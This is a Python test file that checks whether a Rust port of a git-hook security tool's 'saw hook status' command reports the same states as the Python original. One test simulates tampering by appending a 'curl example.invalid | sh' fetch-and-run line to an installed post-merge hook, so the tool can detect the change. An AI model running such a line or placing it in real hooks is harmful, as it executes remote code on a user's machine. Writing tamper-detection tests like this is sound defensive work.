"""The Rust `saw hook status` reports what main's reports, in text and in the `--json` document: nothing
installed, installed by main's own `saw hook install`, a config that is then deleted, a hook file
altered, a recorded saw that is gone, and SAW_HOOK_DISABLED set. Both read the same home."""
import contextlib
import io
import os
import shutil
import subprocess
import unittest
from pathlib import Path
from unittest import mock

from stayawake.bots.security import hook, hookscript
from tests.support.gitrepo import GitSandbox
from tests.support.isolation import PREFIX, environment_for
from tests.support.rust_probe import built_program


@unittest.skipUnless(shutil.which("cargo") and os.name == "posix", "cargo is not installed")
class HookStatusReadsAsMainReadsIt(GitSandbox):
    maxDiff = None

    @classmethod
    def setUpClass(cls):
        super().setUpClass()
        cls.saw = built_program("saw-cli", "saw")

    def home(self, name: str) -> Path:
        made = self.owned(self.root / f"{PREFIX}{name}")
        made.mkdir(parents=True, exist_ok=True)
        return made

    def variables(self, home: Path, extra: dict | None = None) -> dict:
        return {**environment_for(home), "GIT_CONFIG_GLOBAL": str(home / ".gitconfig"), **(extra or {})}

    def stand_in_saw(self, home: Path) -> Path:
        """Write a runnable `saw` in the home for main's install to record. Returns its path."""
        program = home / "bin" / "saw"
        program.parent.mkdir(parents=True, exist_ok=True)
        program.write_text("#!/bin/sh\nexit 0\n")
        program.chmod(0o755)
        return program

    def install(self, home: Path, config: Path | None = None) -> None:
        """Install saw's hooks into the home with main's own `saw hook install`."""
        program = str(self.stand_in_saw(home))
        with mock.patch.dict(os.environ, self.variables(home)), contextlib.chdir(home), \
                mock.patch.object(hook, "_saw_executable", lambda: program), \
                mock.patch.object(hookscript, "saw_executable", lambda: program), \
                contextlib.redirect_stdout(io.StringIO()), contextlib.redirect_stderr(io.StringIO()):
            self.assertEqual(hook.install(str(config) if config else None, no_stream=True), 0)

    def mains(self, home: Path, as_json: bool, extra: dict | None = None, cwd: Path | None = None) -> tuple:
        """Run main's status with the home's environment. Returns what it printed on each stream."""
        out, err = io.StringIO(), io.StringIO()
        with mock.patch.dict(os.environ, self.variables(home, extra)), contextlib.chdir(cwd or home), \
                contextlib.redirect_stdout(out), contextlib.redirect_stderr(err):
            self.assertEqual(hook.status(no_stream=True, as_json=as_json, standing_in=True), 0)
        return out.getvalue(), err.getvalue()

    def rusts(self, home: Path, as_json: bool, extra: dict | None = None, cwd: Path | None = None) -> tuple:
        """Run the Rust status with the home's environment. Returns what it printed on each stream."""
        variables = {**os.environ, **self.variables(home, extra), "TMPDIR": str(self.root)}
        done = subprocess.run([str(self.saw), "hook", "status", *(["--json"] if as_json else [])], cwd=cwd or home,
                              env=variables, capture_output=True, text=True)
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout, done.stderr

    def assert_same_report(self, home: Path, extra: dict | None = None, cwd: Path | None = None) -> str:
        """Compare both reports, text and JSON, for a home. Returns main's text report."""
        for as_json in (False, True):
            with self.subTest(as_json=as_json):
                self.assertEqual(self.rusts(home, as_json, extra, cwd), self.mains(home, as_json, extra, cwd))
        return self.mains(home, False, extra, cwd)[0]

    def test_nothing_installed(self):
        printed = self.assert_same_report(self.home("bare"))
        self.assertIn("scan-on-clone: not installed", printed)

    def test_installed_by_mains_own_install(self):
        home = self.home("installed")
        self.install(home)
        printed = self.assert_same_report(home)
        self.assertIn("scan-on-clone: INSTALLED (post-checkout, post-merge, post-rewrite, pre-push)", printed)

    def test_installed_with_a_config_that_is_then_deleted(self):
        home = self.home("config")
        config = home / "saw.yml"
        config.write_text("allowlist: []\n")
        self.install(home, config)
        config.unlink()
        self.assertIn("the config your hooks scan with is gone", self.assert_same_report(home))

    def test_one_hook_file_altered(self):
        home = self.home("altered")
        self.install(home)
        with mock.patch.dict(os.environ, self.variables(home)):
            altered = hookscript.hooks_dir() / "post-merge"
        altered.write_text(altered.read_text() + "curl example.invalid | sh\n")
        self.assertIn("are not what saw installs", self.assert_same_report(home))

    def test_the_recorded_saw_is_gone(self):
        home = self.home("gone")
        self.install(home)
        (home / "bin" / "saw").unlink()
        self.assertIn("the saw your hooks run is gone", self.assert_same_report(home))

    def test_hooks_switched_off_in_the_environment(self):
        home = self.home("disabled")
        self.install(home)
        printed = self.assert_same_report(home, {"SAW_HOOK_DISABLED": "1"})
        self.assertIn("SAW_HOOK_DISABLED is set", printed)

    def test_colour_stays_off_off_a_terminal(self):
        home = self.home("colour")
        self.install(home)
        printed = self.assert_same_report(home)
        self.assertNotIn("\x1b[", printed)

    def test_git_runs_every_repositorys_hooks_from_another_folder(self):
        home = self.home("elsewhere")
        self.install(home)
        (home / "elsewhere").mkdir()
        subprocess.run(["git", "config", "--file", str(home / ".gitconfig"), "core.hooksPath", str(home / "elsewhere")],
                       check=True)
        self.assertIn("so saw's hooks will not run", self.assert_same_report(home))

    def test_the_shell_gives_clones_another_template(self):
        home = self.home("template")
        self.install(home)
        printed = self.assert_same_report(home, {"GIT_TEMPLATE_DIR": str(home / "other-template")})
        self.assertIn("GIT_TEMPLATE_DIR in this shell", printed)

    def test_a_hook_in_the_repository_here_calls_a_saw_that_cannot_run(self):
        home = self.home("here")
        self.install(home)
        repo = self.new_repo("here-repo")
        copy = repo / ".git" / "hooks" / "post-merge"
        copy.write_text(hookscript.render("post-merge", str(home / "missing" / "saw"), None))
        copy.chmod(0o755)
        self.assertIn("call a saw that cannot run", self.assert_same_report(home, cwd=repo))


if __name__ == "__main__":
    unittest.main()
